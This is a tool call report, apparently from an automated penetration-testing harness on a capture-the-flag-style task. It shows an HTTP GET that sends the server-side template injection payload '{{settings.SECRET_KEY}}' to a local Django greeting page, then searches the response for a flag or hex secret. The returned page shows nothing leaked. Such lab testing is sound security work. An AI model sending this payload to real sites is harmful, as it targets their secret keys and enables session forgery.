# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: ssti_django_settings_probe
- **Call ID**: 3EQukQ65e0zf6OqnGA7yLrEYQfR

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Host: localhost:32816'
https: auto
method: GET
query-params: name={{settings.SECRET_KEY}}
redirect-times: 0
regexp-match: (?i)(flag\{|[a-f0-9]{32,})
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32816/greet/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32816/greet/)
[info] request packet (213 bytes):
GET /greet/?name=%7B%7Bsettings.SECRET_KEY%7D%7D HTTP/1.1
Host: localhost:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32816 is open
[info] dns: 40.833µs, connect: 192.271µs, server: 4.715352ms, total: 5.480568ms
[info] response: HTTP/1.1 200 OK (body size: 42)
[info] request packet [size:213] saved to /home/djx/yakit-projects/temp/http-request-1807311320.txt
[info] response packet [size:283] saved to /home/djx/yakit-projects/temp/http-response-2283159742.txt
[info] response packet (283 bytes):
HTTP/1.1 200 OK
Date: Sat, 30 May 2026 06:40:56 GMT
Server: WSGIServer/0.2 CPython/3.9.25
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Content-Length: 42

<html><body><h1>Hello, </h1></body></html>
[info] searching regexp pattern: (?i)(flag\{|[a-f0-9]{32,})
``````````

## STDERR

(empty)
